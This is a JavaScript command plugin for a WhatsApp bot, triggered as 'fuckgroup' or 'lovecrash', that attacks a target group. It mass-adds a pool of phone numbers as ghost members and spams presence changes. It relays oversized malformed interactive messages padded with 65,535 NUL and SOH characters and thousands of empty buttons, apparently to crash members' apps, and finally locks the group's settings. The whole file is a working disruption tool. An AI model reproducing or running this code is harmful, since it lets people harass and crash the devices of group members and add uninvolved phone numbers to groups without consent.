const { cmd } = require("../rizoo");

async function BandGbv1000(sock, groupJid) {
    if (typeof groupJid !== "string" || !groupJid.endsWith("@g.us")) {
        throw new Error("Target harus JID grup (@g.us)");
    }

    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const jitter = (base) => base + Math.floor(Math.random() * base);

    const ghostPool = [
        "971500000010@s.whatsapp.net",
        "971500000011@s.whatsapp.net",
        "971500000012@s.whatsapp.net",
        "971500000013@s.whatsapp.net",
        "971500000014@s.whatsapp.net",
        "14155552672@s.whatsapp.net",
        "447400000001@s.whatsapp.net",
        "61400000001@s.whatsapp.net",
        "6280000000001@s.whatsapp.net",
        "6281234567891@s.whatsapp.net",
        "6281111111111@s.whatsapp.net",
        "6282222222222@s.whatsapp.net"
    ];

    const pick = () => ghostPool[Math.floor(Math.random() * ghostPool.length)];

    const phases = [
        {
            name: "ghost_add",
            run: async () => {
                for (let i = 0; i < 60; i++) {
                    await sock.groupParticipantsUpdate(groupJid, [pick()], "add").catch(() => {});
                    await sleep(jitter(80));
                }
            }
        },
        {
            name: "presence_zigzag",
            run: async () => {
                const modes = ["composing", "paused", "available", "unavailable", "recording"];
                for (let i = 0; i < 15; i++) {
                    await sock.sendPresenceUpdate(modes[i % modes.length], groupJid).catch(() => {});
                    await sleep(jitter(120));
                }
            }
        },
        {
            name: "status_flood",
            run: async () => {
                const nul = "\u0000".repeat(65535);
                const soh = "\u0001".repeat(65535);
                const btnFactory = () => {
                    const arr = new Array(2000);
                    for (let i = 0; i < arr.length; i++) arr[i] = {};
                    return arr;
                };
                for (let i = 0; i < 25; i++) {
                    const frame = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: nul },
                                    nativeFlowMessage: {
                                        buttons: btnFactory(),
                                        messageParamsJson: soh,
                                        messageVersion: i % 2 === 0 ? 3 : 2
                                    }
                                }
                            }
                        }
                    };
                    await sock.relayMessage(groupJid, frame, {}).catch(() => {});
                    await sleep(jitter(100));
                }
            }
        },
        {
            name: "lock_cascade",
            run: async () => {
                const order = ["restrict", "locked", "announcement"];
                for (const mode of order) {
                    await sock.groupSettingUpdate(groupJid, mode).catch(() => {});
                    await sleep(jitter(250));
                }
            }
        }
    ];

    try {
        for (const phase of phases) {
            await phase.run();
        }
    } catch (err) {
        console.error("BandGbByNecro Error:", err.message);
        throw err;
    }
}

cmd({
    pattern: "fuckgroup",
    alias: ["lovegrup", "lovecrash", "lg"],
    desc: "BandGbv1000 runner",
    category: "owner",
    react: "💗",
    fromMe: true,
    filename: __filename
},
async (conn, mek, m, { body, reply, pushname }) => {
    try {
        const arg = body.split(" ").slice(1).join(" ").trim();
        const target = arg || mek.key.remoteJid;

        if (!target.endsWith("@g.us")) {
            return reply("❌ Target grup hona chahiye.\n\nUse: .lovegroup 123456789-123456@g.us");
        }

        await reply(`💗 chal raha hai: ${target}`);

        await BandGbv1000(conn, target);

        return reply(`✅ done\nTarget: ${target}\nBy: ${pushname}`);
    } catch (err) {
        console.log("LOVEGROUP ERROR:", err);
        return reply(`❌ ERROR\n\n${err.message}`);
    }
});